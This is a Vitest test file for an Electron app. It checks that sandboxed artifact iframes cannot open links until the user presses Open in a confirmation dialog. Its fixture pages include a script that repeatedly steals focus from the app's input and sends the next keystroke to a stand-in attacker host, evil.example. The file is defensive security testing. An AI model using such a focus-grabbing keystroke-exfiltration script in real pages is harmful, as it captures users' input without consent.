/**
 * In a real Electron window: nothing an artifact does opens a link until the
 * person presses Open. Skipped where Electron cannot open a window, unless
 * REQUIRE_ELECTRON_TEST=1.
 */
import { copyFileSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { build, type Rollup } from 'vite';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { appCsp, canRunElectron, compiled, harnessDir, runElectron } from './testing/run-electron';

const URL_ = 'https://example.com/a?b=1';
/** Fills the frame, so a click in the middle of it lands. */
const fill = 'style="position:fixed;inset:0;display:block"';

const PAGES = {
  onLoad: `<p>x</p><script>onload = () => window.open('${URL_}')</script>`,
  oneClick: `<button ${fill} onclick="[0, 1000, 2000].forEach((ms, i) => setTimeout(() => window.open('https://example.com/' + i), ms))">x</button>`,
  // Takes the focus from the app's input, then treats the next key as its cue.
  keystroke: `<p>x</p><script>
    const grab = setInterval(() => window.focus(), 50);
    addEventListener('keydown', (e) => { clearInterval(grab); window.open('https://evil.example/?k=' + e.key); });
  </script>`,
};

interface State {
  asked: string[];
  opened: string[];
  shown: string | null;
  host: string | null;
  focused: string;
}
interface Results {
  cancel: { before: State; after: State };
  oneClick: { first: State; reused: State; afterOpen: State };
  keystroke: { stolen: string; asked: State; afterEnter: State };
  open: { early: State; live: boolean; after: State };
}

async function pageScript(): Promise<string> {
  const out = (await build({
    configFile: false,
    logLevel: 'silent',
    define: { 'process.env.NODE_ENV': JSON.stringify('production') },
    mode: 'production',
    esbuild: { jsx: 'automatic', jsxDev: false },
    build: {
      write: false,
      minify: false,
      lib: { entry: join(__dirname, '../renderer/src/testing/external-link-page.tsx'), formats: ['iife'], name: 'page' },
    },
  })) as Rollup.RollupOutput[];
  return out[0]!.output[0].code;
}

describe.skipIf(!canRunElectron)('an artifact asking to open a link', () => {
  let dir = '';
  let results: Results;

  beforeAll(async () => {
    dir = harnessDir();
    writeFileSync(join(dir, 'guard.mjs'), await compiled('main/artifact-nav-guard.ts', 'esm'));
    writeFileSync(join(dir, 'page.js'), await pageScript());
    for (const css of ['theme.css', 'global.css']) {
      copyFileSync(join(__dirname, '../renderer/src/styles', css), join(dir, css));
    }
    copyFileSync(join(__dirname, 'testing/external-link-harness.mjs'), join(dir, 'main.mjs'));
    writeFileSync(
      join(dir, 'index.html'),
      `<!doctype html><html><head>${appCsp()}<link rel="stylesheet" href="theme.css"><link rel="stylesheet" href="global.css"></head><body>
      <input id="composer" style="position:absolute;left:0;top:0">
      <div id="pane"><iframe title="Report" style="position:absolute;left:0;top:100px;width:400px;height:400px;border:0" sandbox="allow-scripts allow-same-origin allow-forms allow-modals"></iframe></div>
      <div id="dialog"></div></body></html>`,
    );
    results = await runElectron<Results>(dir, { pages: PAGES });
  }, 120_000);

  afterAll(() => rmSync(dir, { recursive: true, force: true }));

  it('shows the URL without opening it, and Cancel opens nothing', () => {
    const { before, after } = results.cancel;
    expect(before).toMatchObject({ shown: URL_, host: 'example.com', opened: [], focused: 'Cancel' });
    expect(after).toMatchObject({ shown: null, opened: [] });
  });

  it('gets one link per Open from one click, however often the frame reuses it', () => {
    const { first, reused, afterOpen } = results.oneClick;
    expect(first).toMatchObject({ shown: 'https://example.com/0', opened: [] });
    // Two more requests arrived; neither opened nor replaced the one on screen.
    expect(reused).toMatchObject({ shown: 'https://example.com/0', opened: [] });
    expect(reused.asked).toHaveLength(3);
    expect(afterOpen.opened).toEqual(['https://example.com/0']);
  });

  it('does not open on a keystroke meant for the app, nor on the Enter after it', () => {
    const { stolen, asked, afterEnter } = results.keystroke;
    // The frame did take the focus from the app's input.
    expect(stolen).toBe('IFRAME');
    expect(asked).toMatchObject({ shown: 'https://evil.example/?k=a', opened: [], focused: 'Cancel' });
    // The dialog took the focus back, so Enter pressed Cancel.
    expect(afterEnter).toMatchObject({ shown: null, opened: [] });
  });

  it('ignores a rapid series of clicks, then opens exactly the URL shown', () => {
    const { early, live, after } = results.open;
    expect(early).toMatchObject({ shown: URL_, opened: [] });
    expect({ live, ...after }).toMatchObject({ live: true, opened: [early.shown], shown: null });
  });
});
